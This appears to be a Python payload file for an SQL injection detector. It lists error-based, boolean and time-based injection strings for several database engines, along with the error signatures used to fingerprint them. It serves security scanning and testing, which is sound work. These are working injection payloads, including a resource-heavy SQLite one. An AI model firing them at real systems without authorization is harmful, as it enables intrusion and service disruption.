# SQLi Detector — payload library
# Each payload group is keyed by detection technique.

ERROR_PAYLOADS = [
    "'",
    "''",
    "`",
    "\"",
    "\\",
    "' OR '1'='1",
    "' OR 1=1--",
    "' OR 1=1#",
    "' OR 1=1/*",
    "') OR ('1'='1",
    "' OR ''='",
    "1' ORDER BY 1--",
    "1' ORDER BY 2--",
    "1' ORDER BY 3--",
    "1 UNION SELECT NULL--",
    "1 UNION SELECT NULL,NULL--",
    "1' UNION SELECT NULL--",
    "'; SELECT SLEEP(0)--",
]

# True-condition payloads (should return normal content)
BOOLEAN_TRUE = [
    "1' AND '1'='1",
    "1 AND 1=1",
    "1' AND 1=1--",
]

# False-condition payloads (should return empty/different content)
BOOLEAN_FALSE = [
    "1' AND '1'='2",
    "1 AND 1=2",
    "1' AND 1=2--",
]

# Time-based payloads — detected by measuring response delta
TIME_PAYLOADS = [
    ("MySQL",      "1' AND SLEEP(4)--",                     4),
    ("MSSQL",      "1'; WAITFOR DELAY '0:0:4'--",           4),
    ("PostgreSQL",  "1'; SELECT pg_sleep(4)--",              4),
    ("Oracle",     "1' AND 1=DBMS_PIPE.RECEIVE_MESSAGE('a',4)--", 4),
    ("SQLite",     "1' AND randomblob(500000000)--",         3),
]

# Error string signatures by database engine
ERROR_SIGNATURES = {
    "MySQL": [
        "you have an error in your sql syntax",
        "warning: mysql",
        "mysql_fetch",
        "mysql_num_rows",
        "supplied argument is not a valid mysql",
        "unclosed quotation mark",
    ],
    "MSSQL": [
        "unclosed quotation mark after the character string",
        "incorrect syntax near",
        "invalid column name",
        "conversion failed when converting",
        "microsoft ole db provider for sql server",
        "odbc sql server driver",
        "[sql server]",
    ],
    "PostgreSQL": [
        "pg_query()",
        "pg_exec()",
        "postgresql error",
        "supplied argument is not a valid postgresql",
        "unterminated quoted string at or near",
        "syntax error at or near",
    ],
    "Oracle": [
        "ora-00933",
        "ora-00907",
        "ora-00942",
        "ora-01756",
        "oracle error",
        "oracle driver",
    ],
    "SQLite": [
        "sqlite_error",
        "sqlite3::query",
        "sqlite_master",
        "no such column",
        "unrecognized token",
    ],
    "Generic": [
        "sqlexception",
        "sqlsyntaxerrorexception",
        "com.mysql.jdbc.exceptions",
        "org.postgresql.util.psqlexception",
        "warning: pg_",
        "invalid query",
        "sql syntax",
        "database error",
        "db error",
    ],
}
